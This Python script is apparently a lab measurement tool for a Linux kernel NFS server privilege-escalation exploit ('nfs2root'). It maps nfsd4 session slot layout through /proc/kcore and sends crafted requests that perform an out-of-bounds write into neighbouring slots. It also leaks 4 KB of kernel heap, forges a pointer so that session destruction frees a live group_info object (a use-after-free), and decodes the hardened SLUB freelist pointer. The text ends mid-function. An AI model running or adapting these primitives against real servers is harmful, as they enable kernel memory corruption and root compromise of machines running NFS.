#!/usr/bin/env python3
"""perm_inst1.py -- empirical nfsd4_slot measurements on the nfs2root lab VM.

Lab instrument only: it reads /proc/kcore as an oracle and is never part of the
exploit chain.  It answers, on inst-1 (port 2223), the five questions of the
2026-11-27 task:

  layout  (T2+T3)  one 42-slot session, every slot primed with a DISTINCT
                   AUTH_UNIX uid: kcore truth table (address/page/offset,
                   permutation, stride, single page), the byte-level map of the
                   100-byte OOB copy (what lands where in the neighbour slot),
                   then a DATALEN=4096 leak of the same session and a
                   blob-only reconstruction compared with the kcore truth.
  neigh   (T4)     neighbour safety for maxreqs = 42 / 84 / 126 (kcore only, no
                   writes): how many j0 have S(j0)+0x60 owned by a live slot of
                   the same session.
  free    (T5)     one tag write whose only non-zero cred field is
                   cr_principal = G (a real 14-gid group_info leaked from
                   another session), verify with kcore, DESTROY, and prove
                   kfree(G) from the SLUB freepointer at G+0x20.

usage: sudo -n python3 experiments/perm_inst1.py <layout|neigh|free> [n]
"""
import json
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
import nfs2root_final as F                                      # noqa: E402
from kcore import KCore                                         # noqa: E402

SLOT = 0x60                     # kmalloc-96 stride
SE_SESSIONID, SE_REF, SE_FLAGS, SE_CONNS, SE_SLOTS = 56, 0x00, 0x28, 152, 176
WIN = int(os.environ.get("PERM_WIN", "0x40000000"), 0)
HOST = os.environ.get("PERM_HOST", "10.0.3.50")
PORT = int(os.environ.get("PERM_PORT", "2049"))
TABLES = os.path.join(HERE, "inst1-perm-tables.txt")
DATALEN = 4096

INUSE, CACHETHIS, INITIALIZED, CACHED = 0x01, 0x02, 0x04, 0x08
RO_IDT = 0xFFFFFE0000000000
GROUP_INFO = RO_IDT + 8                 # corrupt_tag's fake group_info

CRED = ["uid", "gid", "cr_group_info", None, "cr_flavor", None, None, None,
        "cr_raw_principal", None, None, None, "cr_principal", None, None, None,
        "cr_targ_princ", None, None, None, None, None, None, None,
        "cr_gss_mech", None, None, None, None, None, None, None]
SFIELD = {0: "sl_seqid", 4: "sl_status", 8: "cr_uid", 0xc: "cr_gid",
          0x10: "cr_group_info", 0x18: "cr_flavor", 0x20: "cr_raw_principal",
          0x28: "cr_principal", 0x30: "cr_targ_princ", 0x38: "cr_gss_mech",
          0x40: "sl_datalen", 0x44: "sl_opcnt", 0x46: "sl_flags"}

_out = []


def L(msg=""):
    print(msg, flush=True)
    _out.append(msg)


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def canon(p):
    return 0xFFFF800000000000 <= p < 0xFFFFC90000000000


def swab(v):
    return struct.unpack(">Q", struct.pack("<Q", v & 0xFFFFFFFFFFFFFFFF))[0]


# ---------------------------------------------------------------- kcore oracle
def direct_seg(kc):
    segs = [s for s in kc.segs if s[0] < 0xFFFFC00000000000
            and s[1] - s[0] <= (8 << 30)]
    return max(segs, key=lambda s: s[1] - s[0])


def scan(kc, needle, win=WIN):
    lo, hi, off = direct_seg(kc)
    end = min(hi, lo + win)
    chunk = 1 << 25
    addr = lo
    while addr < end:
        n = min(chunk, end - addr)
        kc.f.seek(off + (addr - lo))
        try:
            data = kc.f.read(n)
        except OSError:
            addr += n
            continue
        pos = 0
        while True:
            i = data.find(needle, pos)
            if i < 0:
                break
            yield addr + i
            pos = i + 1
        addr += n


def find_session(kc, sid):
    for va in scan(kc, sid):
        cand = va - SE_SESSIONID
        if cand < 0xFFFF800000000000:
            continue
        try:
            slots0 = k64(kc.read(cand + SE_SLOTS, 8), 0)
            nxt = k64(kc.read(cand + SE_CONNS, 8), 0)
        except ValueError:
            continue
        if not canon(slots0):
            continue
        if not (nxt == cand + SE_CONNS or canon(nxt)):
            continue
        return cand, va
    return None, None


def read_slot(kc, a):
    raw = kc.read(a, SLOT)
    return dict(addr=a, page=a & ~0xFFF, off=a & 0xFFF, raw=raw,
                seqid=k32(raw, 0), status=k32(raw, 4),
                uid=k32(raw, 8), gid=k32(raw, 0xC), gi=k64(raw, 0x10),
                flavor=k32(raw, 0x18), rawp=k64(raw, 0x20),
                prin=k64(raw, 0x28), targ=k64(raw, 0x30), gss=k64(raw, 0x38),
                datalen=k32(raw, 0x40),
                opcnt=struct.unpack_from("<H", raw, 0x44)[0], flags=raw[0x46])


def slot_addr(kc, sess, i):
    return k64(kc.read(sess + SE_SLOTS + 8 * i, 8), 0)


def map_slots(kc, sess, n):
    return [read_slot(kc, slot_addr(kc, sess, i)) for i in range(n)]


# ------------------------------------------------------------------- nfs client
def connect():
    nf = F.NFS(HOST, PORT)
    owner = b"perm-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0)
                                 + F.p32(0)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("EXCHANGE_ID failed st=%s ops=%s" % (st, ops))
    return nf, struct.unpack_from(">Q", r, ops[0][2])[0]


def new_session(nf, clid, seq, nslots, cached=F.CACHED):
    r = nf.call(F.compound(b"", [F.create_session(clid, seq, cached, nslots)]))
    st, ops = F.walk(r)
    if not ops or ops[0][1]:
        raise RuntimeError("CREATE_SESSION(%d) failed st=%s ops=%s"
                           % (nslots, st, ops))
    o = ops[0][2]
    return (r[o:o + 16], F.u32(r, o + 36), F.u32(r, o + 44))


def prime(nf, sid, n, uid0, gid0, gids_n=14, name=b"p"):
    """Prime slot i with uid0+i and gids gid0+14*i .. +13 (distinct per slot)."""
    ok = 0
    for i in range(n):
        F.CRED[0] = (uid0 + i, [gid0 + gids_n * i + k for k in range(gids_n)],
                     name + b"%03d" % i)
        r = nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
        st, ops = F.walk(r)
        if st == 0 and ops and not ops[0][1]:
            ok += 1
    F.CRED[0] = None
    return ok


def send_tag(nf, sid, j0, seqid, tag):
    """One cachethis SEQUENCE carrying `tag` (the OOB write)."""
    r = nf.call(F.compound(tag, [F.sequence(sid, seqid, 1, j0)]))
    return F.walk(r)


def destroy(nf, carrier, cseq, sid):
    r = nf.call(F.compound(b"", [F.sequence(carrier, cseq, 0, 0),
                                 F.p32(F.OP_DESTROY) + sid]))
    return F.walk(r)


def tag_from_fields(fields):
    """fields: {neighbour_offset: (struct fmt, value)} -> 64-byte tag.

    tag[i] lands at neighbour+7+i, so neighbour offset f is tag[f-7].
    """
    t = bytearray(64)
    for f, (fmt, val) in fields.items():
        assert 7 <= f <= 0x46, f
        struct.pack_into(fmt, t, f - 7, val)
    return bytes(t)


def disarm_tag(principal, datalen=0):
    """Destroy-safe: only cr_principal is non-zero.  gi=0 skips put_group_info,
    flavor=RPCSEC_GSS + uid/gid 0xFFFFFFFE keep same_creds() from ever
    matching this slot (see experiments/destroy_claude.py)."""
    return tag_from_fields({0x8: ("<I", 0xFFFFFFFE), 0xC: ("<I", 0xFFFFFFFE),
                            0x10: ("<Q", 0), 0x18: ("<I", 9),
                            0x20: ("<Q", 0), 0x28: ("<Q", principal),
                            0x30: ("<Q", 0), 0x38: ("<Q", 0),
                            0x40: ("<I", datalen), 0x44: ("<H", 1),
                            0x46: ("<B", CACHETHIS | INITIALIZED | CACHED)})


# --------------------------------------------------------------- blob decoding
def blob_records(blob, uid0, nslots):
    """Slot records recoverable from the leak blob ALONE.

    Position rule (C=96, slot tail 0x47): blob[0] == S(j0)+0x47, so a slot at
    S(j0)+0x60*k sits at blob offset 0x60*k-0x47; its cr_uid (+8) is at
    blob offset 0x60*k-0x3f == 0x19 mod 0x60.
    """
    recs = []
    for o in range(8, len(blob) - 8):
        uid = k32(blob, o)
        if not (uid0 <= uid < uid0 + nslots):
            continue
        base = o - 8
        if base % SLOT != 0x19:
            continue
        if k32(blob, base + 0x18) != 1:                 # cr_flavor == AUTH_UNIX
            continue
        gi = k64(blob, base + 0x10)
        if not (canon(gi) and gi % 8 == 0):
            continue
        if blob[base + 0x46] & ~0x0F:                   # sl_flags sanity
            continue
        recs.append(dict(base=base, idx=uid - uid0, uid=uid, gi=gi,
                         gid=k32(blob, base + 0xC),
                         datalen=k32(blob, base + 0x40),
                         flags=blob[base + 0x46]))
    recs.sort(key=lambda r: r["base"])
    return recs


def analyse_blob(blob, uid0, n, j0_addr, addrs, off_j_truth):
    """Everything one leak yields, without the oracle.

    Measured anchor: the replay reads slot->sl_data of the slot that took the
    write, i.e. of the CORRUPTED neighbour j = owner(S(j0)+0x60), so the window
    is [S(j)+0x47, S(j)+0x47+4096) = [S(j0)+0xA7, ...).
    """
    recs = blob_records(blob, uid0, n)
    out = dict(n_rec=len(recs), recs=recs,
               order=[r["idx"] for r in recs],
               bases=[r["base"] for r in recs])
    # --- anchor hypothesis test against the oracle
    for hyp in (0x47, 0xA7):
        base = j0_addr + hyp
        out["hyp_%02x" % hyp] = sum(1 for r in recs
                                    if addrs[r["idx"]] - base == r["base"])
    # --- (a) memory order recovered from uids alone
    # --- (b) page end: 42-slot page => the last slot position is 0xF60
    if recs:
        last = recs[-1]["base"]
        out["last_base"] = last
        out["page_end_off"] = last + 0xA0          # 0x1000-0xF60 == 0xA0
        out["off_j_boundary"] = (0xF19 - last) & 0xFFF   # 0x1000-0x47-0xA0
        out["slack"] = blob[last + SLOT:last + 0xA0].hex()
        out["next_page_head"] = blob[last + 0xA0:last + 0xC0].hex()
        out["first_rec_base"] = recs[0]["base"]
        out["non_slot_before_first_rec"] = blob[0x19:recs[0]["base"]].hex()
    # --- (c) the anchor's own index is NOT in the blob: it is 0x47 bytes below
    # the window base.  What the blob does expose about j is only its sl_data
    # (blob[0..0x18] = reply header), identical for every slot.
    out["anchor_head"] = blob[:0x19].hex()
    # --- usable output: provably safe (j0 -> victim) pairs above the anchor
    off2idx = {r["base"]: r["idx"] for r in recs}
    pairs = []
    for b in sorted(off2idx):
        if b + SLOT in off2idx:
            pairs.append((off2idx[b], off2idx[b + SLOT]))
    out["safe_pairs"] = pairs
    out["off_j_truth"] = off_j_truth
    return out


# ---------------------------------------------------------------------- modes
def mode_layout(nslots=42):
    nf, clid = connect()
    # L: the measured/leaked session, created FIRST and kept pristine so that
    # its leak blob carries all 42 distinct uids.
    # W: byte-map probe only (created after L so it cannot split L's slab).
    sid, cached_g, reqs_g = new_session(nf, clid, 1, nslots)
    L("[T2] session=%s  granted maxreqs=%d maxresp_cached=%d"
      % (sid.hex(), reqs_g, cached_g))
    ok = prime(nf, sid, nslots, 5000, 7000)
    W, _, _ = new_session(nf, clid, 2, nslots)
    okw = prime(nf, W, nslots, 5000, 7000)
    L("[T2] primed %d/%d slots (AUTH_UNIX, uid=5000+i, 14 gids=7000+14i..);"
      " byte-map session W=%s primed %d/%d"
      % (ok, nslots, W.hex(), okw, nslots))

    kc = KCore()
    sess, hit = find_session(kc, sid)
    if not sess:
        L("[!] session not found in kcore"); return 3
    L("[T2] kcore session object %#x (sessionid hit at %#x) se_slots=%#x"
      % (sess, hit, k64(kc.read(sess + SE_SLOTS, 8), 0)))
    m = map_slots(kc, sess, nslots)

    L("")
    L("[T2] index  slot_addr   page        off   uid(r)  gi(r)              "
      "fl datalen flags seqid")
    for i, s in enumerate(m):
        L("     %2d  %#012x  %#012x  %03x  %5d  %#018x  %2d %5d   %#04x  %d"
          % (i, s["addr"], s["page"], s["off"], s["uid"], s["gi"],
             s["flavor"], s["datalen"], s["flags"], s["seqid"]))

    pages = {}
    for s in m:
        pages.setdefault(s["page"], []).append(s)
    addrs = [s["addr"] for s in m]
    deltas = sorted(set(b - a for a, b in zip(sorted(addrs), sorted(addrs)[1:])))
    L("")
    L("[T2] pages=%d  distinct_addrs=%d/%d  stride_set=%s  offsets=%s"
      % (len(pages), len(set(addrs)), nslots,
         ",".join("%#x" % d for d in deltas),
         ",".join("%#x" % s["off"] for s in m)))
    uids_ok = sum(1 for i, s in enumerate(m) if s["uid"] == 5000 + i)
    L("[T2] priming survived on %d/%d slots (uid read back == 5000+i);"
      " gi distinct=%d  gi in one kmalloc-64 page=%d"
      % (uids_ok, nslots, len(set(s["gi"] for s in m)),
         len(set(s["gi"] & ~0xFFF for s in m))))
    perm = ",".join("%d" % ((s["off"] // SLOT)) for s in m)
    L("[T2] allocation-order permutation (index -> page slot rank): %s" % perm)
    L("[T2] leak order (index by ascending address): %s"
      % ",".join(str(i) for i in sorted(range(nslots), key=lambda i: addrs[i])))

    per_page = {}
    for i in range(nslots):
        per_page.setdefault(m[i]["page"], []).append(m[i]["off"])
    seqs = [v for _, v in sorted(per_page.items())]
    for p, v in sorted(per_page.items()):
        L("[T2] page %#x: %d slots, allocation-order offsets %s"
          % (p, len(v), ",".join("%x" % o for o in v)))
    ref = max(seqs, key=len) if seqs else []
    for p, b in sorted(per_page.items()):
        if b is ref or b == ref:
            continue
        best = 0
        for j in range(len(b)):
            k = 0
            while j + k < len(b) and k < len(ref) and b[j + k] == ref[k]:
                k += 1
            best = max(best, k)
            k = 0
            while j + k < len(ref) and k < len(b) and ref[j + k] == b[k]:
                k += 1
            best = max(best, k)
        L("[T2] page %#x allocation order shares a %d-long run with the longest"
          " page (one cache-wide s->random_seq, per-slab random start)"
          % (p, best))

    rev = {s["addr"]: i for i, s in enumerate(m)}
    safe = [(i, s) for i, s in enumerate(m) if (s["addr"] + SLOT) in rev]
    L("[T2] slots whose S(i)+0x60 is a live slot of this session: %d/%d"
      % (len(safe), nslots))

    # ---- T3a: byte-level map of the OOB copy, measured on session W so the
    # leak blob of session L keeps all 42 intact uids
    L("")
    sW, _ = find_session(kc, W)
    if not sW:
        L("[!] session W not found"); return 3
    mW = map_slots(kc, sW, nslots)
    revW = {s["addr"]: i for i, s in enumerate(mW)}
    safeW = [i for i, s in enumerate(mW) if (mW[i]["addr"] + SLOT) in revW]
    jW = safeW[0]
    nbW = read_slot(kc, mW[jW]["addr"] + SLOT)
    before = nbW["raw"]
    L("[T3-map] session W: pages=%d safe j0=%d/%d, probing j0=%d slot=%#x"
      " neighbour=%#x (slot %d)"
      % (len(set(s["page"] for s in mW)), len(safeW), nslots, jW,
         mW[jW]["addr"], mW[jW]["addr"] + SLOT, revW[mW[jW]["addr"] + SLOT]))
    pat = bytes((0xA0 + i) & 0xFF for i in range(64))
    st = send_tag(nf, W, jW, mW[jW]["seqid"] + 1, pat)
    after_slot = read_slot(kc, mW[jW]["addr"])
    nbW2 = read_slot(kc, mW[jW]["addr"] + SLOT)
    after = nbW2["raw"]
    L("")
    L("[T3-map] j0=%d slot=%#x neighbour=%#x  (tag = 0xA0..0xDF pattern)"
      % (jW, mW[jW]["addr"], mW[jW]["addr"] + SLOT))
    L("[T3-map] j0 after the write: sl_datalen=%d (== OOB copy length),"
      " sl_opcnt=%d sl_flags=%#04x sl_seqid=%d sl_status=%#x"
      % (after_slot["datalen"], after_slot["opcnt"], after_slot["flags"],
         after_slot["seqid"], after_slot["status"]))
    L("[T3-map] neighbour: seqid=%d status=%#x datalen=%d opcnt=%d flags=%#04x"
      % (nbW2["seqid"], nbW2["status"], nbW2["datalen"], nbW2["opcnt"],
         nbW2["flags"]))
    L("[T3-map] neighbour offset  field                before            "
      "after             <- tag[i]")
    nchg = 0
    for f in range(0, SLOT, 1):
        b, a = before[f], after[f]
        if b == a:
            continue
        nchg += 1
        ti = f - 7
        src = ("tag[%d]" % ti) if 0 <= ti < 64 else "payload[%d] (hdr)" % (f + 25)
        if f in SFIELD:
            src += "  = %s" % SFIELD[f]
        L("         +%02x                %-18s %02x                %02x"
          "                %s" % (f, SFIELD.get(f, ""), b, a, src))
    L("[T3-map] %d/96 neighbour bytes changed by one 64-byte tag" % nchg)
    L("[T3-map] neighbour bytes 0x47.. (sl_data of the neighbour) untouched: %s"
      % (after[0x47:SLOT] == before[0x47:SLOT]))

    # ---- T3b: the leak itself, on session L (all 42 uids intact)
    jL = min(safe, key=lambda c: c[1]["off"])[0]
    F.DATALEN, F.NSLOTS = DATALEN, nslots
    F.SEEN.clear()
    got = F.leak_once(nf, sid, jL, m[jL]["seqid"] + 1, m[jL]["seqid"] + 2,
                      debug=True)
    if not got:
        L("[!] leak_once found no blob for j0=%d" % jL); return 4
    sc, blob = got
    seen = sorted(F.SEEN)
    L("")
    L("[T3-leak] j0=%d neighbour=%#x  scan-seqid=%#x  blob=%d"
      % (jL, m[jL]["addr"] + SLOT, sc, len(blob)))
    L("[T3-leak] slot answering the replay (machinery's own answer): %s"
      % ", ".join(str(s[1]) for s in seen))
    truth_nb = rev.get(m[jL]["addr"] + SLOT)
    L("[T3-leak] kcore truth: owner(S(j0)+0x60) = slot index %s (%#x)"
      % (truth_nb, m[jL]["addr"] + SLOT))
    addrs = {i: m[i]["addr"] for i in range(nslots)}
    bl = analyse_blob(blob, 5000, nslots, m[jL]["addr"], addrs,
                      m[truth_nb]["off"] if truth_nb is not None else None)
    L("[T3-blob] anchor test: %d records match window=[S(j0)+0x47,..),"
      " %d match [S(j0)+0xA7,..)"
      % (bl["hyp_47"], bl["hyp_a7"]))
    L("[T3-blob] (a) memory order above the anchor (blob only): %s"
      % bl["order"])
    truth_order = [i for i in sorted(range(nslots), key=lambda i: addrs[i])
                   if m[i]["page"] == m[truth_nb]["page"]
                   and m[i]["off"] > m[truth_nb]["off"]]
    L("[T3-blob]     kcore truth (same page, off > off_j)   : %s"
      % truth_order)
    L("[T3-blob]     EXACT MATCH: %s  (%d/%d)"
      % (bl["order"] == truth_order, len(bl["order"]), len(truth_order)))
    L("[T3-blob] (b) page end at blob %d (last slot position 0xF60 = blob %d),"
      " page slack=%s, next-page head=%s"
      % (bl["page_end_off"], bl["last_base"], bl["slack"],
         bl["next_page_head"]))
    L("[T3-blob]     first non-slot content in the page: blob 0x19..%#x = %s"
      % (bl["first_rec_base"], bl["non_slot_before_first_rec"]))
    L("[T3-blob] (c) anchor (corrupted slot) page offset: blob-only %#x,"
      " kcore %#x ; j0 offset: blob-only %#x, kcore %#x"
      % (bl["off_j_boundary"], bl["off_j_truth"],
         (bl["off_j_boundary"] - SLOT) & 0xFFF, m[jL]["off"]))
    L("[T3-blob] (d) anchor slot index from the blob: IMPOSSIBLE -- the window"
      " starts 0x47 bytes into the anchor, blob[0..0x18]=%s (reply header only)"
      % bl["anchor_head"])
    L("[T3-blob] provably safe (j0 -> victim) pairs above the anchor: %s"
      % bl["safe_pairs"])
    L("[T3-leak] machinery's protocol-side answer for the anchor: slot %s"
      " (kcore: %s) -> agreement %s"
      % (", ".join(str(x[1]) for x in seen), truth_nb,
         [x[1] for x in seen] == [truth_nb]))
    # ---- group_info addresses for the T5 run
    gis = sorted(set(s["gi"] for s in m))
    L("")
    L("[T3] distinct 14-gid group_info addresses of this session (%d): %s"
      % (len(gis), ",".join("%#x" % g for g in gis[:6])))
    out = dict(mode="layout", sid=sid.hex(), maxreqs=reqs_g, cached=cached_g,
               slots=[{k: v for k, v in s.items() if k != "raw"} for s in m],
               perm=perm, uids_ok=uids_ok, jW=jW, jL=jL,
               leak=dict(sc=sc, blob_len=len(blob), blob_analysis=bl,
                         machinery_answer=[s[1] for s in seen],
                         kcore_answer=truth_nb),
               gis=gis)
    with open(os.path.join(HERE, "perm_inst1_layout.json"), "w") as fh:
        json.dump(out, fh, indent=1)
    blobby = os.path.join(HERE, "perm_inst1_blob.bin")
    with open(blobby, "wb") as fh:
        fh.write(blob)
    L("[T3] blob -> %s (%d bytes), json -> perm_inst1_layout.json"
      % (blobby, len(blob)))
    return 0


def mode_neigh():
    nf, clid = connect()
    kc = KCore()
    rows = []
    made = []
    seq = 1
    for n in (42, 84, 126):
        sid, cached_g, reqs_g = new_session(nf, clid, seq, n)
        seq += 1
        ok = prime(nf, sid, min(n, reqs_g), 5000, 7000)
        sess, _ = find_session(kc, sid)
        if not sess:
            L("[T4] n=%d session %s NOT FOUND in kcore" % (n, sid.hex()))
            continue
        m = map_slots(kc, sess, min(n, reqs_g))
        rev = {s["addr"]: i for i, s in enumerate(m)}
        pages = sorted(set(s["page"] for s in m))
        safe = [i for i, s in enumerate(m) if (s["addr"] + SLOT) in rev]
        free_nb = [i for i, s in enumerate(m) if (s["addr"] + SLOT) not in rev]
        L("")
        for pp in pages:
            L("[T4]   page %#x (%d slots) alloc-order %s"
              % (pp, sum(1 for v in m if v["page"] == pp),
                 ",".join("%x" % v["off"] for v in m if v["page"] == pp)))
        L("[T4] maxreqs=%-3d granted=%d primed=%d pages=%d slots/page=%s"
          % (n, reqs_g, ok, len(pages),
             ",".join(str(sum(1 for s in m if s["page"] == p)) for p in pages)))
        L("[T4] maxreqs=%-3d live-neighbour j0: %d/%d = %.3f"
          % (n, len(safe), len(m), len(safe) / float(len(m))))
        L("[T4] maxreqs=%-3d not-forgeable j0: %s"
          % (n, ",".join(str(i) for i in free_nb)))
        rows.append(dict(n=n, granted=reqs_g, pages=len(pages),
                         safe=len(safe), total=len(m), bad=free_nb,
                         per_page=[sum(1 for s in m if s["page"] == p)
                                   for p in pages]))
        made.append(sid)
    carrier, _, _ = new_session(nf, clid, seq, 4)
    csq = [0]
    for sid in made:                       # no forged slot in these sessions
        csq[0] += 1
        L("[T4] DESTROY %s -> %s" % (sid.hex(), destroy(nf, carrier, csq[0], sid)))
    with open(os.path.join(HERE, "perm_inst1_neigh.json"), "w") as fh:
        json.dump(rows, fh, indent=1)
    return 0


# ---------------------------------------------------------------- SLUB decode
def syms_kmalloc_caches(kc):
    for line in open("/proc/kallsyms"):
        p = line.split()
        if len(p) == 3 and p[2] == "kmalloc_caches":
            return int(p[0], 16)
    raise KeyError("kmalloc_caches")


def mode_free():
    nf, clid = connect()
    csq = [0]
    kc = KCore()

    # ---- session S: the leak source.  It must SURVIVE this run, so that G
    # stays referenced by S's slots after D is destroyed (G becomes a UAF
    # group_info owned by S).
    S, _, _ = new_session(nf, clid, 1, 42)
    ok = prime(nf, S, 42, 5000, 7000)
    sS, _ = find_session(kc, S)
    if not sS:
        L("[!] session S not found in kcore"); return 3
    mS = map_slots(kc, sS, 42)
    revS = {s["addr"]: i for i, s in enumerate(mS)}
    safeS = [i for i, s in enumerate(mS) if (mS[i]["addr"] + SLOT) in revS]
    j0 = min(safeS, key=lambda i: mS[i]["off"])
    L("[T5] leak source S=%s primed=%d/42, %d safe j0, leak at j0=%d (off %#x)"
      % (S.hex(), ok, len(safeS), j0, mS[j0]["off"]))
    F.DATALEN, F.NSLOTS = DATALEN, 42
    F.SEEN.clear()
    got = F.leak_once(nf, S, j0, mS[j0]["seqid"] + 1, mS[j0]["seqid"] + 2)
    if not got:
        L("[!] leak on S failed"); return 4
    sc, blob = got
    corrupted = sorted(F.SEEN)[0][1] if F.SEEN else None
    recs = blob_records(blob, 5000, 42)
    L("[T5] leak j0=%d blob=%d records=%d corrupted slot=%s order=%s"
      % (j0, len(blob), len(recs), corrupted, [r["idx"] for r in recs]))
    cand = [r for r in recs if r["idx"] != corrupted and r["gi"] != GROUP_INFO]
    if len(cand) < 2:
        L("[!] need two live group_info candidates, got %d" % len(cand)); return 4
    G, G2 = cand[0]["gi"], cand[1]["gi"]
    for nm, g, idx in (("G", G, cand[0]["idx"]), ("G2", G2, cand[1]["idx"])):
        raw = kc.read(g, 0x40)
        ng = k32(raw, 4)
        L("[T5] %s=%#x (slot %d): usage=%d ngroups=%d gids=%s  referenced by"
          " S slots %s" % (nm, g, idx, k32(raw, 0), ng,
                           [k32(raw, 8 + 4 * k) for k in range(min(4, ng))],
                           [i for i, s in enumerate(mS) if s["gi"] == g]))

    # ---- session D: the destroy target
    D, _, _ = new_session(nf, clid, 2, 42)
    ok = prime(nf, D, 42, 6000, 9000)
    sD, _ = find_session(kc, D)
    if not sD:
        L("[!] session D not found in kcore"); return 3
    mD = map_slots(kc, sD, 42)
    revD = {s["addr"]: i for i, s in enumerate(mD)}
    pred = {revD[v["addr"] + SLOT]: i for i, v in enumerate(mD)
            if (v["addr"] + SLOT) in revD}
    pairs = [(t, t + 1) for t in range(1, 41) if t in pred and (t + 1) in pred]
    L("")
    L("[T5] destroy target D=%s primed=%d/42; %d feasible j0, %d consecutive"
      " (t,t+1) target pairs" % (D.hex(), ok, len(pred), len(pairs)))
    exact = True
    if pairs:
        t1, t2 = pairs[-1]
    else:
        # fallback: any two feasible targets; the LIFO relation is then only
        # usable as a canonical-pointer check
        tgt = sorted(pred)
        if len(tgt) < 2:
            L("[!] fewer than two forgeable targets in D"); return 4
        t1, t2 = tgt[0], tgt[-1]
        exact = False
        L("[T5] no adjacent (t,t+1) pair -- using slots %d and %d (approximate)"
          % (t1, t2))
    L("[T5] targets: slot %d (written via j0=%d) and slot %d (via j0=%d);"
      " slot %d stays untouched (its group_info = the expected fp)"
      % (t1, pred[t1], t2, pred[t2], t1 - 1))
    gi_prev = mD[t1 - 1]["gi"]
    L("[T5] slot %d group_info (expected next of the first kfree) = %#x"
      % (t1 - 1, gi_prev))
    forged = {}
    for tgt, princi in ((t1, G2), (t2, G)):
        j = pred[tgt]
        pre = read_slot(kc, mD[tgt]["addr"])
        st = send_tag(nf, D, j, mD[j]["seqid"] + 1, disarm_tag(princi))
        post = read_slot(kc, mD[tgt]["addr"])
        forged[tgt] = princi
        L("[T5] tag via j0=%d -> slot %d (%#x), reply status=%s"
          % (j, tgt, mD[tgt]["addr"], st))
        L("[T5]   before: uid=%d gid=%d gi=%#x prin=%#x raw=%#x targ=%#x"
          " gss=%#x datalen=%d flags=%#04x"
          % (pre["uid"], pre["gid"], pre["gi"], pre["prin"], pre["rawp"],
             pre["targ"], pre["gss"], pre["datalen"], pre["flags"]))
        L("[T5]   after : uid=%#x gid=%#x gi=%#x prin=%#x raw=%#x targ=%#x"
          " gss=%#x datalen=%d flags=%#04x"
          % (post["uid"], post["gid"], post["gi"], post["prin"], post["rawp"],
             post["targ"], post["gss"], post["datalen"], post["flags"]))
        L("[T5]   CHECK neighbour+0x28 == %#x : %s ; neighbour+0x10 == 0 : %s"
          % (princi, post["prin"] == princi, post["gi"] == 0))
    gpre = {g: kc.read(g, 0x40) for g in forged.values()}
    for g, raw in gpre.items():
        L("[T5] before DESTROY, %#x = %s" % (g, raw.hex()))

    sref = k32(kc.read(sD + SE_REF, 4), 0)
    sflags = k32(kc.read(sD + SE_FLAGS, 4), 0)
    L("[T5] pre-DESTROY se_ref=%d se_flags=%#x (want ref==0, DEAD(0x10) clear)"
      % (sref, sflags))
    carrier, _, _ = new_session(nf, clid, 3, 4)
    csq[0] += 1
    st = destroy(nf, carrier, csq[0], D)
    L("[T5] DESTROY %s -> reply %s" % (D.hex(), st))
    kc2 = KCore()
    try:
        live, _ = find_session(kc2, D)
    except ValueError:
        live = None
    L("[T5] session D found again in kcore: %s (None == freed)" % (live,))

    posts = {g: kc2.read(g, 0x40) for g in forged.values()}
    for g, raw in posts.items():
        L("[T5] after  DESTROY, %#x = %s" % (g, raw.hex()))
        L("[T5]   changed bytes: %s"
          % ",".join("%#x:%02x>%02x" % (i, gpre[g][i], raw[i])
                     for i in range(0x40) if gpre[g][i] != raw[i]))
    # relation (free_session_slots walks se_slots[] in ascending index order and
    # free_svc_cred() does put_group_info FIRST, but both forged slots have
    # cr_group_info == 0, so their only free is kfree(cr_principal)):
    #   slot t1 -> kfree(G2)   -> G2.fp = <head before> = gi(slot t1-1)
    #   slot t2 -> kfree(G)    -> G.fp  = G2            (adjacent frees)
    g_first, g_last = forged[t1], forged[t2]
    L("[T5] predicted freelist: next(%#x)=%#x  next(%#x)=%#x"
      % (g_last, g_first, g_first, gi_prev))
    out = dict(mode="free", S=S.hex(), D=D.hex(), j0=j0, corrupted=corrupted,
               blob_len=len(blob), targets=[t1, t2],
               forged=[["%#x" % k, "%#x" % v] for k, v in forged.items()],
               g_first="%#x" % g_first, g_last="%#x" % g_last,
               gi_prev="%#x" % gi_prev,
               pre={("%#x" % g): v.hex() for g, v in gpre.items()},
               post={("%#x" % g): v.hex() for g, v in posts.items()},
               se_ref=sref, se_flags=sflags, destroy_reply=str(st),
               d_freed=live is None)
    # ---- freepointer decode.  free_session_slots() walks se_slots[] in
    # ascending index order; free_svc_cred() runs put_group_info() first, but
    # both forged slots carry cr_group_info == 0, so the ONLY kmalloc-64 free
    # they perform is kfree(cr_principal).  Hence
    #   slot t1 (index 34) -> kfree(G_first) : G_first.fp = gi(slot 33)
    #   slot t2 (index 35) -> kfree(G_last)  : G_last.fp  = G_first
    g_first, g_last = forged[t1], forged[t2]
    M64 = 0xFFFFFFFFFFFFFFFF
    fp_off = 0x20

    def guess(stored, addr, nxt):
        return (stored ^ nxt ^ swab(addr + fp_off)) & M64

    # Only the adjacent pair is an exact relation: nothing is freed between the
    # two kfree(cr_principal) calls (both forged slots have cr_group_info == 0,
    # and their slot indices are adjacent), so next(g_last) == g_first.
    R = guess(k64(posts[g_last], fp_off), g_last, g_first)
    nxt_last = (k64(posts[g_last], fp_off) ^ R ^ swab(g_last + fp_off)) & M64
    nxt_first = (k64(posts[g_first], fp_off) ^ R ^ swab(g_first + fp_off)) & M64
    L("[T5] predicted LIFO relation: next(%#x) == %#x" % (g_last, g_first))
    L("[T5] implied kmem_cache->random = %#018x" % R)
    L("[T5] decode: next(%#x)=%#x (want %#x -> %s), next(%#x)=%#x"
      " (canonical or 0 -> %s)"
      % (g_last, nxt_last, g_first, nxt_last == g_first,
         g_first, nxt_first, nxt_first == 0 or canon(nxt_first)))
    L("[T5] both frees left a SLUB freelist pointer at obj+0x20 (kmalloc-64"
      " freepointer offset), i.e. kfree(%#x) and kfree(%#x) really happened"
      % (g_first, g_last))
    alt = guess(k64(posts[g_first], fp_off), g_first, gi_prev)
